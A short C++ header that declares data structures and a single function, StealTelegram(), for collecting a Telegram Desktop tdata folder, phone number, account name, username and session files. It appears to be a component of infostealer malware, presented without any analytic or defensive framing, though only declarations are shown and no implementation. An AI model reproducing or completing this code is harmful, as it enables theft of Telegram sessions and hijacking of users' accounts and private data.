#pragma once
#include <string>
#include <vector>
#include <cstdint>

struct TgFile {
    std::string rel;
    std::vector<uint8_t> data;
};

struct TgOut {
    bool found = false;
    std::string tdataPath;
    std::string phone;
    std::string account;
    std::string username;
    int nfiles = 0;
    std::vector<TgFile> files;
    std::string summary;
};

TgOut StealTelegram();
